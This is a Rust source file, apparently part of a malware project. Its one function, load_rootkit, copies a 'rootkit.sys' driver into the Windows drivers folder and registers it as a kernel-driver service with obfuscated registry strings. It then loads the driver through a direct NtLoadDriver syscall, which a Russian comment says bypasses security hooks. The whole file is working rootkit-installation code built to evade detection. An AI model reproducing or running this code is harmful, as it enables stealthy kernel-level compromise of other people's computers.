use windows::Win32::System::Registry::*;
use std::ffi::OsStr;
use std::os::windows::ffi::OsStrExt;
use obfstr::obfstr;
use crate::syscalls::*;

pub unsafe fn load_rootkit() {
    let sys_path = "C:\\Windows\\System32\\drivers\\rootkit.sys";
    
    if let Ok(exe) = std::env::current_exe() {
        let payload = exe.parent().unwrap().join("rootkit.sys");
        if payload.exists() { let _ = std::fs::copy(&payload, sys_path); }
    }

    let subkey = obfstr!("SYSTEM\\CurrentControlSet\\Services\\rootkit");
    let subkey_w: Vec<u16> = OsStr::new(subkey).encode_wide().chain(std::iter::once(0)).collect();
    let mut hkey = HKEY::default();
    
    if RegCreateKeyW(HKEY_LOCAL_MACHINE, windows::core::PCWSTR(subkey_w.as_ptr()), &mut hkey).is_ok() {
        let img = obfstr!("\\??\\C:\\Windows\\System32\\drivers\\rootkit.sys");
        let img_w: Vec<u16> = OsStr::new(img).encode_wide().chain(std::iter::once(0)).collect();
        let name = obfstr!("ImagePath").encode_utf16().chain(std::iter::once(0)).collect::<Vec<u16>>();
        
        let _ = RegSetValueExW(hkey, windows::core::PCWSTR(name.as_ptr()), 0, REG_SZ, Some(std::slice::from_raw_parts(img_w.as_ptr() as *const u8, img_w.len() * 2)));
        
        let type_data: u32 = 1; // KERNEL_DRIVER
        let t_name = obfstr!("Type").encode_utf16().chain(std::iter::once(0)).collect::<Vec<u16>>();
        let _ = RegSetValueExW(hkey, windows::core::PCWSTR(t_name.as_ptr()), 0, REG_DWORD, Some(std::slice::from_raw_parts(&type_data as *const u32 as *const u8, 4)));
        let _ = RegCloseKey(hkey);
    }

    // Прямой сисколл для загрузки драйвера (SSN для NtLoadDriver ~ 0x1B)
    let reg_path = obfstr!("\\Registry\\Machine\\System\\CurrentControlSet\\Services\\rootkit");
    let reg_path_w: Vec<u16> = OsStr::new(reg_path).encode_wide().chain(std::iter::once(0)).collect();
    
    // Вызов NtLoadDriver через сисколл (обходит хуки)
    direct_syscall(0x1B, reg_path_w.as_ptr() as usize, 0, 0, 0, 0, 0);
}
